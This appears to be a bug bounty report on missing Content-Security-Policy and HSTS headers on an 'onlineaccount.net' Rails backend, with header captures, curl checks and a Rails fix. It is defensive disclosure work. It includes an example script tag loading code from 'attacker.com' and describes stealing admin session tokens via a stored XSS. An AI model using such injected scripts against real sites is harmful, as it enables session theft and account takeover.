# Report 90: Missing Security Headers on ONA Rails Backend (No CSP, No HSTS)

## Summary
The ONA (Online Account) Rails API backend is missing both a `Content-Security-Policy` (CSP) header and a `Strict-Transport-Security` (HSTS) header across all instances. The absence of CSP directly amplifies the impact of the stored XSS vulnerability documented in Report 86 (unauthenticated feedback endpoint). Without CSP, there is no browser-enforced restriction on script execution, data exfiltration destinations, or iframe embedding.

## Severity
**Medium** (CVSS 3.1: 5.4)

**CVSS Vector**: AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N

## Affected Systems
- All ONA Rails backend instances: `app.onlineaccount.net`, `ct-nw.onlineaccount.net`, `northwestregisteredagent.onlineaccount.net`, and any other `*.onlineaccount.net` ONA instance
- The CT frontend SPA bundles are served from CloudFront/S3 and are not affected by this issue, but all API responses and authenticated pages served by the Rails backend lack these headers

## Technical Details

### Observed Response Headers (ONA Backend)
```
HTTP/2 200
date: ...
content-type: application/json; charset=utf-8
x-frame-options: SAMEORIGIN
x-xss-protection: 0
x-content-type-options: nosniff
x-download-options: noopen
x-permitted-cross-domain-policies: none
referrer-policy: strict-origin-when-cross-origin
x-runtime: ...
vary: Origin
```

**Missing**:
- `Content-Security-Policy` — no policy at all
- `Strict-Transport-Security` — no HSTS

### Comparison: IAM Service Headers (Secure)
The `iam.corporatetools.com` Rails service correctly sets:
```
strict-transport-security: max-age=31536000; includeSubDomains
```
Demonstrating that NWRA engineers are aware of these headers and have applied them selectively — the ONA backend has been overlooked.

### Direct Impact: CSP Amplifies Stored XSS
Report 86 documents that `POST /api/v3/client/feedback` stores arbitrary HTML/JavaScript payloads without sanitization. When an admin user views the feedback at `GET /api/v3/admin/feedback`, the stored payload executes in their browser.

**Without CSP**, the executed XSS payload can:
- Exfiltrate admin session tokens to any attacker-controlled domain (no `connect-src` restriction)
- Load external scripts (`<script src="https://attacker.com/evil.js">`) with no `script-src` restriction
- Embed the admin view in an attacker-controlled iframe (no `frame-ancestors` restriction beyond `x-frame-options: SAMEORIGIN`)
- Access the `fetch()` API to pivot across all ONA API endpoints using the admin's session

**With a restrictive CSP**, the same XSS payload would be significantly constrained:
```
Content-Security-Policy: default-src 'self'; script-src 'self'; connect-src 'self' https://id.corporatetools.com; frame-ancestors 'self'
```

### Impact of Missing HSTS
Without HSTS, every new browser session starts with an unprotected HTTP request window. Combined with the missing `Secure` flag on `_interslice_session` (Report 89), this creates a chain:
1. User navigates to `http://app.onlineaccount.net/`
2. Session cookie transmitted unencrypted before the HTTP→HTTPS redirect
3. Attacker on the network intercepts the cookie

### Verification
```bash
# Confirm no CSP or HSTS on ONA backend
curl -si https://app.onlineaccount.net/api/v3/client/feedback/sites \
  -H "X-HackerOne-Handle: peytonnafziger" | grep -iE "content-security-policy|strict-transport"
```
**Output**: (empty — neither header is present)

```bash
# Confirm IAM has HSTS (shows selective application)
curl -si https://iam.corporatetools.com/health \
  -H "X-HackerOne-Handle: peytonnafziger" | grep -i "strict-transport"
```
**Output**: `strict-transport-security: max-age=31536000; includeSubDomains`

## Chained Impact Summary

| Finding | Severity Without Missing Headers | Severity With Missing Headers |
|---------|----------------------------------|-------------------------------|
| Stored XSS (Report 86) | High | Critical — unrestricted exfiltration |
| Session Cookie Missing Secure (Report 89) | Low | Medium — combined with no HSTS |
| CORS Wildcard (Reports 82, 83) | High | High+ — no CSP connect-src to limit |

## Recommended Fix

### 1. Add Content-Security-Policy
```ruby
# config/application.rb or an initializer
config.action_dispatch.default_headers.merge!(
  'Content-Security-Policy' => [
    "default-src 'self'",
    "script-src 'self'",
    "style-src 'self' 'unsafe-inline'",
    "connect-src 'self' https://id.corporatetools.com https://id.northwestregisteredagent.com",
    "img-src 'self' data: https:",
    "frame-ancestors 'self' https://spectra.corporatetools.com",
    "object-src 'none'",
    "base-uri 'self'"
  ].join('; ')
)
```

### 2. Enable HSTS
```ruby
# config/environments/production.rb
config.force_ssl = true  # Enables HSTS + HTTP→HTTPS redirect
# Default HSTS max-age is 31536000 (1 year)
```

## References
- [OWASP: Content Security Policy](https://owasp.org/www-community/controls/Content_Security_Policy)
- [MDN: Strict-Transport-Security](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Strict-Transport-Security)
- [Rails Security Guide: HSTS](https://guides.rubyonrails.org/security.html#http-strict-transport-security-hsts)
